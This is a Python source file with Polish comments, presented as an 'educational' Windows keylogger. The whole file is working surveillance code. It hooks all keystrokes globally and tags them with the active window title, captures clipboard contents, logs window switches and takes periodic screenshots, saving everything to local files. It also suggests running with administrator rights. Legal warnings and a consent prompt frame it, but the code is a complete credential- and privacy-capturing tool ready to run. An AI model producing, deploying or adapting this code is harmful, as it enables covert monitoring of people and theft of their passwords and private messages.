#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
KEYLOGGER EDUKACYJNY - TYLKO DO CELÓW EDUKACYJNYCH!

⚠️  WAŻNE OSTRZEŻENIE PRAWNE ⚠️
Ten program jest narzędziem edukacyjnym do nauki o cyberbezpieczeństwie.
Używaj TYLKO:
- W środowisku laboratoryjnym/testowym
- Na własnych komputerach
- Z wyraźną autoryzacją właściciela systemu
- Do celów edukacyjnych i badawczych

NIELEGALNE jest używanie tego programu do:
- Monitorowania cudzych komputerów bez zgody
- Kradzieży danych
- Naruszania prywatności innych osób

Autor nie ponosi odpowiedzialności za nielegalne użycie tego kodu.
"""

import os
import sys
import time
import threading
import platform
from datetime import datetime
from pathlib import Path

# Sprawdź czy to Windows
if platform.system() != 'Windows':
    print("⚠️  Ten keylogger działa tylko na systemie Windows!")
    print("Wykryto system:", platform.system())
    sys.exit(1)

# Import bibliotek Windows
try:
    from pynput import keyboard
    from PIL import ImageGrab
    import win32gui
    import win32clipboard
    import win32con
except ImportError as e:
    print("❌ Błąd importu bibliotek!")
    print(f"Brakuje: {e}")
    print("\nZainstaluj wymagane biblioteki:")
    print("pip install pynput pillow pywin32")
    sys.exit(1)


class AdvancedKeylogger:
    """
    Zaawansowany keylogger edukacyjny dla Windows

    Funkcje:
    - Globalne przechwytywanie klawiszy
    - Automatyczne screenshoty
    - Monitoring aktywnego okna
    - Monitoring schowka systemowego
    - Logowanie do pliku w czasie rzeczywistym
    """

    def __init__(self, log_dir="logs", screenshot_interval=60):
        """
        Inicjalizacja keyloggera

        Args:
            log_dir: Katalog na logi i screenshoty
            screenshot_interval: Interwał robienia screenshotów (sekundy)
        """
        # Konfiguracja
        self.log_dir = Path(log_dir)
        self.screenshot_interval = screenshot_interval
        self.running = False

        # Utworzenie katalogów
        self.log_dir.mkdir(exist_ok=True)
        self.screenshot_dir = self.log_dir / "screenshots"
        self.screenshot_dir.mkdir(exist_ok=True)

        # Pliki logów
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.keylog_file = self.log_dir / f"keylog_{timestamp}.txt"
        self.window_log_file = self.log_dir / f"windows_{timestamp}.txt"
        self.clipboard_log_file = self.log_dir / f"clipboard_{timestamp}.txt"

        # Zmienne stanu
        self.current_window = None
        self.last_clipboard = ""
        self.key_buffer = []

        # Wątki
        self.screenshot_thread = None
        self.window_monitor_thread = None
        self.clipboard_monitor_thread = None

        print("✅ Keylogger zainicjalizowany")
        print(f"📁 Katalog logów: {self.log_dir.absolute()}")

    def log_keystroke(self, key_name):
        """Loguje naciśnięcie klawisza"""
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        window = self.get_active_window()

        log_entry = f"[{timestamp}] [{window}] {key_name}\n"

        # Zapis do pliku
        with open(self.keylog_file, 'a', encoding='utf-8') as f:
            f.write(log_entry)

        # Zapis do bufora (dla wyświetlania)
        self.key_buffer.append(key_name)
        if len(self.key_buffer) > 100:
            self.key_buffer.pop(0)

    def on_press(self, key):
        """Callback wywoływany przy naciśnięciu klawisza"""
        try:
            # Zwykłe znaki
            if hasattr(key, 'char') and key.char is not None:
                self.log_keystroke(key.char)
            # Klawisze specjalne
            else:
                key_name = str(key).replace('Key.', '').upper()
                self.log_keystroke(f"[{key_name}]")

                # Screenshot przy PrintScreen
                if key == keyboard.Key.print_screen:
                    self.take_screenshot(reason="PrintScreen key")
        except Exception as e:
            print(f"❌ Błąd w on_press: {e}")

    def on_release(self, key):
        """Callback wywoływany przy puszczeniu klawisza"""
        # Zatrzymaj keylogger przy Ctrl+Shift+Q
        if key == keyboard.Key.esc:
            # Można dodać kombinację klawiszy do zatrzymania
            pass
        return True

    def get_active_window(self):
        """Pobiera tytuł aktywnego okna"""
        try:
            window = win32gui.GetForegroundWindow()
            window_title = win32gui.GetWindowText(window)
            return window_title if window_title else "Unknown"
        except:
            return "Unknown"

    def monitor_active_window(self):
        """Monitoruje zmiany aktywnego okna"""
        while self.running:
            try:
                window = self.get_active_window()
                if window != self.current_window and window != "Unknown":
                    self.current_window = window
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                    log_entry = f"[{timestamp}] Zmiana okna: {window}\n"

                    with open(self.window_log_file, 'a', encoding='utf-8') as f:
                        f.write(log_entry)

                    print(f"🪟 {window}")

                time.sleep(1)
            except Exception as e:
                print(f"❌ Błąd w monitor_active_window: {e}")
                time.sleep(1)

    def get_clipboard_text(self):
        """Pobiera tekst ze schowka"""
        try:
            win32clipboard.OpenClipboard()
            try:
                data = win32clipboard.GetClipboardData(win32con.CF_UNICODETEXT)
                return data
            except:
                return None
            finally:
                win32clipboard.CloseClipboard()
        except:
            return None

    def monitor_clipboard(self):
        """Monitoruje zmiany w schowku"""
        while self.running:
            try:
                clipboard_text = self.get_clipboard_text()

                if clipboard_text and clipboard_text != self.last_clipboard:
                    self.last_clipboard = clipboard_text
                    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

                    log_entry = f"[{timestamp}] Skopiowano do schowka:\n{clipboard_text}\n{'-'*50}\n"

                    with open(self.clipboard_log_file, 'a', encoding='utf-8') as f:
                        f.write(log_entry)

                    print(f"📋 Schowek: {clipboard_text[:50]}...")

                time.sleep(2)
            except Exception as e:
                # Schowek może być zablokowany przez inną aplikację
                time.sleep(2)

    def take_screenshot(self, reason="periodic"):
        """Robi screenshot ekranu"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = self.screenshot_dir / f"screenshot_{timestamp}.png"

            screenshot = ImageGrab.grab()
            screenshot.save(filename)

            print(f"📸 Screenshot: {filename.name} ({reason})")
            return filename
        except Exception as e:
            print(f"❌ Błąd przy robieniu screenshota: {e}")
            return None

    def periodic_screenshots(self):
        """Robi periodyczne screenshoty"""
        while self.running:
            try:
                self.take_screenshot(reason="periodic")
                time.sleep(self.screenshot_interval)
            except Exception as e:
                print(f"❌ Błąd w periodic_screenshots: {e}")
                time.sleep(self.screenshot_interval)

    def start(self):
        """Uruchamia keylogger"""
        if self.running:
            print("⚠️  Keylogger już działa!")
            return

        self.running = True

        print("\n" + "="*60)
        print("🚀 KEYLOGGER EDUKACYJNY - URUCHOMIONY")
        print("="*60)
        print(f"📝 Log klawiszy: {self.keylog_file.name}")
        print(f"🪟 Log okien: {self.window_log_file.name}")
        print(f"📋 Log schowka: {self.clipboard_log_file.name}")
        print(f"📸 Screenshoty co {self.screenshot_interval}s w: {self.screenshot_dir.name}/")
        print("="*60)
        print("ℹ️  Aby zatrzymać, naciśnij Ctrl+C w tym oknie")
        print("="*60)
        print()

        # Zapis nagłówka do plików
        header = f"=== Keylogger uruchomiony: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} ===\n"
        with open(self.keylog_file, 'w', encoding='utf-8') as f:
            f.write(header)
        with open(self.window_log_file, 'w', encoding='utf-8') as f:
            f.write(header)
        with open(self.clipboard_log_file, 'w', encoding='utf-8') as f:
            f.write(header)

        # Uruchom wątki monitorujące
        self.screenshot_thread = threading.Thread(target=self.periodic_screenshots, daemon=True)
        self.screenshot_thread.start()

        self.window_monitor_thread = threading.Thread(target=self.monitor_active_window, daemon=True)
        self.window_monitor_thread.start()

        self.clipboard_monitor_thread = threading.Thread(target=self.monitor_clipboard, daemon=True)
        self.clipboard_monitor_thread.start()

        # Uruchom przechwytywanie klawiszy (blokujące)
        try:
            with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
                listener.join()
        except KeyboardInterrupt:
            self.stop()

    def stop(self):
        """Zatrzymuje keylogger"""
        if not self.running:
            return

        print("\n" + "="*60)
        print("🛑 Zatrzymywanie keyloggera...")
        print("="*60)

        self.running = False

        # Poczekaj na zakończenie wątków
        time.sleep(2)

        # Podsumowanie
        print("\n📊 PODSUMOWANIE:")
        print(f"📁 Wszystkie logi zapisane w: {self.log_dir.absolute()}")

        try:
            keylog_size = self.keylog_file.stat().st_size
            print(f"⌨️  Klawisze: {keylog_size} bajtów")
        except:
            pass

        try:
            screenshots = list(self.screenshot_dir.glob("*.png"))
            print(f"📸 Screenshoty: {len(screenshots)} plików")
        except:
            pass

        print("="*60)
        print("✅ Keylogger zatrzymany")
        print()


def main():
    """Główna funkcja programu"""
    print("""
╔═══════════════════════════════════════════════════════════╗
║                                                           ║
║          KEYLOGGER EDUKACYJNY - Windows Edition           ║
║                                                           ║
║  ⚠️  TYLKO DO CELÓW EDUKACYJNYCH I BADAWCZYCH ⚠️          ║
║                                                           ║
║  Używaj odpowiedzialnie i zgodnie z prawem!              ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝
    """)

    # Ostrzeżenie
    print("⚠️  TEN PROGRAM JEST NARZĘDZIEM EDUKACYJNYM!")
    print("   Używaj tylko na własnych komputerach lub z autoryzacją.")
    print()

    # Potwierdzenie
    try:
        response = input("Czy potwierdzasz, że masz prawo używać tego programu na tym komputerze? (tak/nie): ")
        if response.lower() not in ['tak', 't', 'yes', 'y']:
            print("❌ Program anulowany.")
            sys.exit(0)
    except KeyboardInterrupt:
        print("\n❌ Program anulowany.")
        sys.exit(0)

    print()

    # Konfiguracja
    try:
        interval = input("Interwał screenshotów w sekundach [domyślnie: 60]: ").strip()
        interval = int(interval) if interval else 60
    except (ValueError, KeyboardInterrupt):
        interval = 60

    # Utworzenie i uruchomienie keyloggera
    try:
        keylogger = AdvancedKeylogger(screenshot_interval=interval)
        keylogger.start()
    except KeyboardInterrupt:
        print("\n")
        if 'keylogger' in locals():
            keylogger.stop()
    except Exception as e:
        print(f"\n❌ BŁĄD: {e}")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    # Sprawdź uprawnienia administratora (opcjonalne, ale zalecane)
    try:
        import ctypes
        is_admin = ctypes.windll.shell32.IsUserAnAdmin()
        if not is_admin:
            print("⚠️  UWAGA: Program nie działa z uprawnieniami administratora.")
            print("   Niektóre funkcje mogą nie działać poprawnie.")
            print("   Zalecane uruchomienie jako administrator.\n")
    except:
        pass

    main()
